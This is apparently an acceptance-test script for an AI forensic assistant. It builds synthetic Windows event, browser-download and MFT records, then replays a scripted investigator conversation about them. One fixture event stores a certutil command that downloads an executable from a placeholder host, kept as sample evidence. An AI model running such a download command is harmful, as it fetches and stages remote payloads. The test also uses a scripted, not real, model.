"""Retained 6.200 acceptance using synthetic originals and scripted inference only."""
import argparse
import hashlib
import json
import os
from pathlib import Path
import sys
sys.path.insert(0,str(Path(__file__).resolve().parents[1]))


def fixture(root):
    from forensic_assistant.database.db import connect,register_source,insert_events
    from forensic_assistant.database import sources
    from forensic_assistant.database.artifacts import register,add_object,add_timestamp
    from forensic_assistant.ingest.normalize import normalize,SECURITY
    root.mkdir(parents=True,exist_ok=True);path=root/'synthetic.db'
    if path.exists():raise ValueError('Use a new output directory; existing fixtures are never overwritten')
    db=connect(path);sid=sources.create(db,hostname='training-ws',volume_root='C:')
    sha='a'*64;register_source(db,sha,100,'training.evtx');sources.assign(db,sid,[sha],reason='Synthetic fixture')
    ids=[]
    for i,(image,command,minute) in enumerate([
        ('cmd.exe','cmd.exe /c certutil -urlcache -f https://training.example/parcel.exe C:\\Lab\\parcel.exe','00'),
        ('maintainer.exe','maintainer.exe --inventory','02'),('backup.exe','backup.exe --daily','03'),
        ('helpdesk.exe','helpdesk.exe --approved-session','04')]):
        xml=f'<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="{SECURITY}"/><EventID>4688</EventID><Channel>Security</Channel><TimeCreated SystemTime="2024-06-01T10:{minute}:00Z"/></System><EventData><Data Name="NewProcessName">{image}</Data><Data Name="CommandLine">{command}</Data></EventData></Event>'
        event=normalize(xml,sha,'training.evtx',i);insert_events(db,[event]);ids.append(event.id)
    xml='<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Windows Defender"/><EventID>1121</EventID><Channel>Microsoft-Windows-Windows Defender/Operational</Channel><TimeCreated SystemTime="2024-06-01T10:00:17Z"/></System><EventData><Data Name="Process Name">cmd.exe</Data><Data Name="Path">C:\\Lab\\parcel.exe</Data></EventData></Event>'
    event=normalize(xml,sha,'training.evtx',4);insert_events(db,[event]);ids.append(event.id)
    for family,hashchar,clock in [('browser','b','09:59:45'),('mft','c','09:59:46')]:
        digest=hashchar*64;name='History' if family=='browser' else 'MFT'
        register_source(db,digest,100,name);sources.assign(db,sid,[digest],reason='Synthetic fixture')
        eid=family.upper()+':'+digest+':1'
        register(db,dict(evidence_id=eid,source_type=family,artifact_type='browser_download' if family=='browser' else 'mft_record',
            file_sha256=digest,source_file=name,locator_json='{}',original_json=json.dumps(dict(
            url='https://training.example/parcel.exe',target_path='C:\\Lab\\parcel.exe',url_chain=[],state_name='complete'))))
        add_timestamp(db,eid,dict(slot='recorded',timestamp_utc='2024-06-01T'+clock+'Z',source='Synthetic',
            meaning='Browser download start' if family=='browser' else 'MFT SI Created',normalization_status='normalized'))
        add_object(db,eid,'path','download_target' if family=='browser' else 'file_path','C:\\Lab\\parcel.exe')
        if family=='mft':db.execute('INSERT INTO mft_records VALUES (?,1,1,1,0,100,NULL,NULL,1024,?,?)',(eid,'{}',b''))
        else:
            db.execute("INSERT INTO ingestion_batches VALUES ('synthetic-browser',?,'2024-06-01',NULL,'History','synthetic','complete')",(sid,))
            run=db.execute("INSERT INTO ingestion_runs(source_file,file_sha256,started_utc,status,batch_id) VALUES ('History',?,'2024-06-01','complete','synthetic-browser')",(digest,)).lastrowid
            db.execute("INSERT INTO browser_contexts VALUES ('synthetic-browser-context',?,'edge','Default',?,'{}')",(digest,digest))
            db.execute("INSERT INTO browser_record_occurrences VALUES (?,'synthetic-browser-context',?)",(eid,run))
        ids.append(eid)
    assert not db.execute('PRAGMA foreign_key_check').fetchone()
    db.commit();db.close()
    return path,sid,ids


def response(text):return dict(text=text,tool_calls=[],finish_reason='stop',usage=dict(prompt_tokens=1200,completion_tokens=120,total_tokens=1320),cost=None)


def run(root):
    from forensic_assistant.conversational_ai.contracts import authorize,FAMILIES
    from forensic_assistant.conversational_ai.service import Session
    from forensic_assistant.conversational_ai.provider import ScriptedProvider
    from forensic_assistant.conversational_ai.assistant import Assistant,render
    from forensic_assistant.conversational_ai.assistant_collaboration import PREFIX,unpack
    from forensic_assistant.conversational_ai.workspace import events,reconstruct
    root=Path(root);path,sid,ids=fixture(root)
    before=hashlib.sha256(path.read_bytes()).hexdigest();captured=[];turns=[]
    def respond(messages):
        data=json.loads(messages[1]['content']);q=data['question'];captured.append(messages)
        if 'assistant-intent-v2' in messages[0]['content']:
            kind={'What suspicious activity occurred?':'exploratory','What could this command do?':'interpret_evidence',
                  'That command was not approved by our organization.':'analyst_context',
                  'Does the supplied context change the interpretation?':'interpret_evidence',
                  'Does this prove successful execution?':'interpret_evidence'}[q]
            return response(json.dumps(dict(contract='assistant-intent-v2',intent=kind,candidate_ids=[],evidence_ref=None,clarification=None)))
        packet=unpack(json.loads(next(m['content'][len(PREFIX):] for m in messages if m['content'].startswith(PREFIX))))
        assert packet['original_pages'] and 'No tools' in messages[0]['content']
        if q=='Does the supplied context change the interpretation?':assert data['analyst_context']['items'][0]['statement']=='That command was not approved by our organization.'
        return response(json.dumps(dict(contract='assistant-explanation-v1',answer='The disclosed records provide investigative leads. Recorded invocation does not establish completed effects; download causality and successful payload execution remain unresolved.',status='partially_answered',context_question='Was this command authorized?' if q=='What could this command do?' else None)))
    provider=ScriptedProvider([respond]*16)
    scope=authorize(path,[sid],'2024-06-01T00:00:00Z','2024-06-02T00:00:00Z',FAMILIES,'openai','scripted')
    session=Session(scope,provider,lambda _:True);assistant=Assistant(session)
    def ask(q,**kw):
        before_requests=session.used['requests'];before_ops=session.used['operations'];a=assistant.ask(q,**kw)
        turns.append(dict(question=q,answer=a,requests=session.used['requests']-before_requests,operations=session.used['operations']-before_ops))
        assert not session.closed
        return a
    try:
        first=ask('What suspicious activity occurred?')
        assert first['observations'] and first['interpretation']
        # The actual production selection surface, not fabricated model EIDs.
        candidate=next(p for p in first['observations'] if p['evidence_id']==ids[0])
        action=assistant.context()['suggestions'].index('inspect_original@'+candidate['evidence_id'])+1
        ask(str(action),selection=action);assert turns[-1]['requests']==0
        ask('What could this command do?');assert turns[-1]['answer']['context_question']
        ask('That command was not approved by our organization.');assert turns[-1]['operations']==0
        ask('Does the supplied context change the interpretation?')
        # Expose the second clock through the same approved retrieval path.
        second=ask('Search for the process maintainer.exe.')
        refs=[session.workspace.display_reference(ids[0]),second['display_refs'][second['observations'][0]['evidence_id']]]
        timing=ask('/elapsed '+' '.join(refs));assert __import__('decimal').Decimal(timing['derived'][0]['seconds'])==120
        ask('Select invocation',reference=refs[0])
        ask('Does this prove successful execution?')
        summary=ask('Summarize our findings');assert summary['analyst_context']['items'] and summary['consolidated']['observations']
        old=summary['analyst_context']['items'][0]['id']
        correction=ask('/context replace '+old+' The command was an approved simulation; its effects are still unknown.')
        assert correction['analyst_context']['items'][0]['supersedes']==old
        assert session.workspace.db.execute('SELECT status FROM notes WHERE id=?',(old,)).fetchone()[0]=='superseded'
    finally:session.close()
    one=reconstruct(session.journal.path,root/'replay-one');two=reconstruct(session.journal.path,root/'replay-two')
    assert one==two and before==hashlib.sha256(path.read_bytes()).hexdigest() and session.worker.process.poll() is not None
    es=list(events(session.journal.path));metrics=[e['data'] for e in es if e['kind']=='assistant_turn_metrics']
    (root/'conversation.txt').write_text('\n\n'.join('Investigator: '+t['question']+'\n'+render(t['answer']) for t in turns),encoding='utf-8')
    from forensic_assistant import __version__
    report=dict(version=__version__,context_measurements=[{k:e['data'].get(k) for k in ('input_tokens','method','request_bytes','fits')} for e in es if e['kind']=='context_candidate'],checks=dict(reconstruction_equal=one==two,evidence_unchanged=True,worker_closed=True,context_retained=True,exact_elapsed_seconds='120',numbered_without_inference=True),
                turns=metrics,journal=str(session.journal.path),provider='Scripted only; reported token counts are synthetic, not measured model quality',
                request_sizes=[len(json.dumps(m,ensure_ascii=True).encode()) for m in captured])
    (root/'report.json').write_text(json.dumps(report,indent=2),encoding='utf-8')
    return report


if __name__=='__main__':
    parser=argparse.ArgumentParser(description=__doc__);parser.add_argument('--output',type=Path,required=True);args=parser.parse_args()
    args.output.mkdir(parents=True,exist_ok=True);os.environ['LOCALAPPDATA']=str(args.output.resolve())
    print(json.dumps(run(args.output),indent=2))
